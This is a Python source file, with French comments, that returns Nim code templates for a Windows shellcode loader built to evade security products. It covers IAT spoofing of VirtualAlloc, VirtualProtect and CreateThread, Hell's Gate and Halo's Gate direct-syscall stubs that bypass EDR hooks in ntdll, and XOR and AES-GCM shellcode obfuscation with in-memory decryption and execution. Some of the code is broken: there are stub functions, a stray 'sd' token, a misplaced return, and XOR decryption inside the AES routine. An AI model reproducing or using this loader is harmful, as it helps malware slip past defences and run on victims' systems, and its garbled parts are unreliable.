def inject_dll(input_file, output_folder):
    # Votre logique ici
    print("DLL injection...")
    return True

def apply_iat_spoofing():
    return """

proc iat_VirtualAlloc(kernel32:HMODULE,len:SIZE_T): LPVOID=
  let address_VirtualAlloc = GetProcAddress(kernel32,"VirtualAlloc")
  # pointeur de fonction
  type VirtualAllocFunc = proc(
    address: LPVOID,
    size: SIZE_T,
    allocType:DWORD,
    protect: DWORD
    ): LPVOID {.stdcall.}

  let pointer_VirtualAlloc = cast[VirtualAllocFunc](address_VirtualAlloc)

  let buffer = pointer_VirtualAlloc(nil,len, MEM_COMMIT,PAGE_READ_WRITE)

  return buffer


proc iat_VirtualProtect(kernel32: HMODULE,mem_allocated: LPVOID,size:SIZE_T,new_protect: DWORD,old_protect: PDWORD ):bool=
  
  let address_virtualProtect = GetProcAddress(kernel32,"VirtualProtect")

  type VirtualProtectFunc = proc(
    address:LPVOID,
    size : SIZE_T,
    allocType:DWORD,
    old_protect:PDWORD): WINBOOL {.stdcall.}

  let pointer_VirtualProtect = cast[VirtualProtectFunc](address_virtualProtect)

  let ret_val= pointer_VirtualProtect(mem_allocated,size,PAGE_EXECUTE_READ, old_protect)
  return ret_val

proc iat_CreateThread(kernel32:HMODULE,threadId:LPDWORD,mem_allocated:LPTHREAD_START_ROUTINE) : HANDLE = 
  let address_CreateThread = GetProcAddress(kernel32,"CreateThread")

  type CreateThreadFunc = proc(
    security_attribute: LPSECURITY_ATTRIBUTES,
    size: SIZE_T,
    start_address: LPTHREAD_START_ROUTINE,
    parameter: LPVOID,
    flags: DWORD,
    lpThreadId: LPDWORD
  ): HANDLE {.stdcall.}
  let pointer_createThread = cast[CreateThreadFunc](address_CreateThread)

  let handle = pointer_createThread(
  nil,
  0,
  mem_allocated,
  nil,
  0,
  threadId
  )

  return handle

proc Main() =
  # Chargement de la DLL
  let kernel32 = LoadLibraryA("kernel32.dll")
  let allocated = iat_VirtualAlloc(kernel32,shellcode.len)


  copyMem(allocated, unsafeAddr shellcode[0], shellcode.len)
  var oldProtect: DWORD
  # discard VirtualProtect(allocated, cast[SIZE_T](shellcode.len), PAGE_EXECUTE_READ, addr oldProtect)


  let iat_protect = iat_VirtualProtect(kernel32,allocated,shellcode.len,PAGE_EXECUTE_READ, addr old_protect)

  if iat_protect == 0 :
    quit(0)

  var threadId: DWORD
  let thread = iat_CreateThread(kernel32,addr threadId,cast[LPTHREAD_START_ROUTINE](allocated))
  # let thread = CreateThread(
  #   nil,                                    # lpThreadAttributes
  #   0,                                      # dwStackSize
  #   cast[LPTHREAD_START_ROUTINE](allocated), # lpStartAddress
  #   nil,                                    # lpParameter
  #   0,                                      # dwCreationFlags
  #   addr threadId                           # lpThreadId
  # )
  if thread == 0:
    echo "thread creation failed"
  discard WaitForSingleObject(thread,INFINITE)
  discard CloseHandle(thread)

  
    """

def hells_gate():
    return """
import winim/lean
import winim/core

proc ft_hell_syscall0(sysId: uint32): uint32 {.asmNoStackFrame.} =
    asm \"\"\"
        mov %rcx, %rax
        syscall
        ret
    \"\"\"

proc ft_hell_syscall1(sysId: uint32, arg1: pointer): int32 {.asmNoStackFrame.} =
    asm \"\"\"
        mov %rdx, %r10
        mov %rcx, %rax
        syscall
        ret
    \"\"\"

proc ft_hell_syscall2(sysId: uint32, arg1: pointer, arg2: pointer): int32 {.asmNoStackFrame.} =
    asm \"\"\"
        mov %rdx, %r10    
        mov %rcx, %rax    
        syscall
        ret
    \"\"\"

proc ft_hell_syscall3(sysId: uint32, arg1: pointer, arg2: pointer, arg3: pointer): int32 {.asmNoStackFrame.} =
    asm \"\"\"
        mov %rdx, %r10    
        mov %rcx, %rax   
        syscall
        ret
    \"\"\"

proc ft_get_syscall_id(ft_func: string): uint32 =
    # Récupérer le module ntdll.dll chargé en mémoire
    let hNtdll = GetModuleHandleA("ntdll.dll")
    if hNtdll == 0:
        echo "ntdll.dll introuvable."
        return

    # Récupérer l'adresse de la fonction exportée
    let funcAddr = GetProcAddress(hNtdll, ft_func)
    if funcAddr == nil:
        echo "Fonction introuvable dans ntdll."
        return

    let basePtr = cast[ptr UncheckedArray[byte]](funcAddr)
    var syscall_id: uint32 = 0

    for i in 0 ..< 120:
        if basePtr[i]     == 0x4C and
            basePtr[i + 1] == 0x8B and
            basePtr[i + 2] == 0xD1 and
            basePtr[i + 3] == 0xB8:

            syscall_id =
                uint32(basePtr[i + 4]) or
                (uint32(basePtr[i + 5]) shl 8) or
                (uint32(basePtr[i + 6]) shl 16) or
                (uint32(basePtr[i + 7]) shl 24)
            break

    return syscall_id
    """

def halos_gate():
    return"""
import winim/lean
import winim/core

proc ft_halo_syscall0(sysId: uint32,syscallAddr: pointer): int32 {.asmNoStackFrame.} =
    asm \"\"\"
        xor %r10, %r10          
        mov %rcx, %rax
        jmp *%rdx               
    \"\"\"

proc ft_halo_syscall1(sysId: uint32,arg1: pointer,syscallAddr: pointer): int32 {.asmNoStackFrame.} =
    asm \"\"\"
        mov %rdx, %r10      
        mov %rcx, %rax      
        jmp *%r8           
    \"\"\"

proc ft_halo_syscall2(sysId: uint32,arg1: pointer,arg2: pointer,syscallAddr: pointer): int32 {.asmNoStackFrame.} =
    asm \"\"\"
        mov %rdx, %r10 
        mov %rcx, %rax
        jmp *%r9
    \"\"\"

proc ft_halo_syscall3(sysId: uint32,arg1: pointer,arg2: pointer,arg3: pointer,syscallAddr: pointer): int32 {.asmNoStackFrame.} =
    asm \"\"\"
        mov %rdx, %r10
        mov %rcx, %rax
        mov 0x28(%rsp), %r11
        jmp *%r11
    \"\"\"

proc is_stub_hooked(p: ptr UncheckedArray[byte]): bool =
    # Un stub Nt sain commence toujours par : 4C 8B D1 B8
    if p[0] != 0x4C or p[1] != 0x8B or p[2] != 0xD1 or p[3] != 0xB8:
        return true
    return false

proc extract_syscall_id(p: ptr UncheckedArray[byte]): uint32 =
    return uint32(p[4]) or
        (uint32(p[5]) shl 8) or
        (uint32(p[6]) shl 16) or
        (uint32(p[7]) shl 24)


proc find_syscall_addr(base: pointer): pointer =
    let p = cast[ptr UncheckedArray[byte]](base)
    for i in 0 ..< 64:
        if p[i] == 0x0F and p[i+1] == 0x05:
            return cast[pointer](cast[uint64](base) + uint64(i))
    return nil

proc ft_halo_gate(ft_func: string, search_range: int = 20): (uint32, pointer) =
    let hNtdll = GetModuleHandleA("ntdll.dll")
    if hNtdll == 0:
        return (0, nil)

    let target = GetProcAddress(hNtdll, ft_func)
    if target == nil:
        return (0, nil)

    let base = cast[ptr UncheckedArray[byte]](target)

    # Cas sans hook
    if not is_stub_hooked(base):
        let id = extract_syscall_id(base)
        let address = find_syscall_addr(target)
        return (id, address)

    # Cas avec hook
    for i in 1 .. search_range:
        # ---- scan vers le bas ----
        let down = cast[pointer](cast[uint64](target) - uint64(i * 0x20))
        let pDown = cast[ptr UncheckedArray[byte]](down)

        if not is_stub_hooked(pDown):
            let id = extract_syscall_id(pDown)
            let realId = id + uint32(i)
            let address = find_syscall_addr(down)
            return (realId, address)

        # ---- scan vers le haut ----
        let up = cast[pointer](cast[uint64](target) + uint64(i * 0x20))
        let pUp = cast[ptr UncheckedArray[byte]](up)

        if not is_stub_hooked(pUp):
            let id = extract_syscall_id(pUp)
            let realId = id - uint32(i)
            let address = find_syscall_addr(up)
            return (realId, address)
    
    return (0, nil)


    """

def xor_cypher():
    return"""
proc xor_tab(tab: array[322,byte]): array[322,byte] =
    var copy: array[322,byte] = tab
    for i in 0 ..< tab.len:
        copy[i] = tab[i] xor 0x41
    return copy

    """

def aes_cypher():
    return
"""
proc initial_vector():array[12, byte] =
  var iv: array[12, byte]
  for i in 0..<12:
    iv[i] = byte(i * 3)

  return iv

proc generate_key():array[32, byte]=
  var key: array[32, byte]
  for i in 0..<32:
    key[i] = byte(i + 10)

  return key
  

proc exec_just_in_time(param: LPVOID): DWORD {.stdcall.} =
  # Récupérer les paramètres
  let params = cast[ptr ThreadParams](param)
  let shellcodeAddr = cast[ptr UncheckedArray[byte]](params.memAddr)
  
  # Déchiffrer directement en mémoire
  for i in 0 ..< params.shellcodeLen:
    shellcodeAddr[i] = shellcodeAddr[i] xor 0x41
  


  # Changer permissions pour exécution
  var oldProtect: DWORD
  discard VirtualProtect(params.memAddr, cast[SIZE_T](params.shellcodeLen), 
                         PAGE_EXECUTE_READ, addr oldProtect)
  
  # Exécuter le shellcode déchiffré
  let shellcodeFunc = cast[proc() {.stdcall.}](params.memAddr)
  shellcodeFunc()
  
  return 0

proc exec_thread_with_aes(shellcode_obf: array[322, byte],tag: array[16, byte],ctx: GCM[aes256]):
  let processId = GetCurrentProcessId()
  echo "Current process ID: ", processId
  
  # Allouer mémoire
  var allocated: LPVOID = VirtualAlloc(nil, shellcode_obf.len, MEM_COMMIT, PAGE_READWRITE)

  
  # Copier le shellcode obfusqué
  copyMem(allocated, unsafeAddr shellcode_obf[0], shellcode_obf.len)
  
  # Préparer les paramètres
  var thread_param = cast[ptr ThreadParams](alloc(sizeof(ThreadParams)))
  thread_param.memAddr = allocated
  thread_param.shellcodeLen = shellcode_obf.len
  
  # Créer le thread
  var threadId: DWORD
  let thread = CreateThread(
    nil,
    0,
    cast[LPTHREAD_START_ROUTINE](exec_just_in_time),
    cast[LPVOID](thread_param),  # Passer le pointeur
    0,
    addr threadId
  )sd

  if thread == 0:
    echo "Thread creation failed"
    dealloc(thread_param)
    discard VirtualFree(allocated, 0, MEM_RELEASE)
    return
  
  echo "Thread created with ID: ", threadId
  discard WaitForSingleObject(thread, INFINITE)
  discard CloseHandle(thread)
  
  # Nettoyer
  dealloc(thread_param)
  discard VirtualFree(allocated, 0, MEM_RELEASE)



var iv: array[12, byte]
iv = initial_vector():


var key: array[32, byte]
key = generate_key()



# Tag d'authentification (128 bits)
var tag: array[16, byte]
var shellcode_enc: array[shellcode.len, byte]
# Chiffrement avec GCM
var ctx: GCM[aes256]
ctx.init(key, iv, @[])  # @[] = pas de données additionnelles authentifiées
ctx.encrypt(shellcode, shellcode_enc)
ctx.getTag(tag)
ctx.clear()
# Obfusquer et exécuter
exec_thread_with_aes(shellcode_enc,tag,ctx)


echo "Chiffré (hex): ", shellcode_enc.toHex()
echo "Tag d'authentification: ", tag.toHex()

# Déchiffrement et vérification
var decrypted = newSeq[byte](shellcode_enc.len)
ctx.init(key, iv, @[])
ctx.decrypt(shellcode_enc, decrypted)



# Vérification du tag
var verifyTag: array[16, byte]
ctx.getTag(verifyTag)

if tag == verifyTag:
  echo "✓ Tag vérifié : message authentique"
  var messageDecrypte = newString(decrypted.len)
  for i in 0..<decrypted.len:
    messageDecrypte[i] = char(decrypted[i])
  echo "Déchiffré: ", messageDecrypte
else:
  echo "✗ Erreur : message modifié ou corrompu"

ctx.clear()
echo ""


"""
    
def python_main():
    return 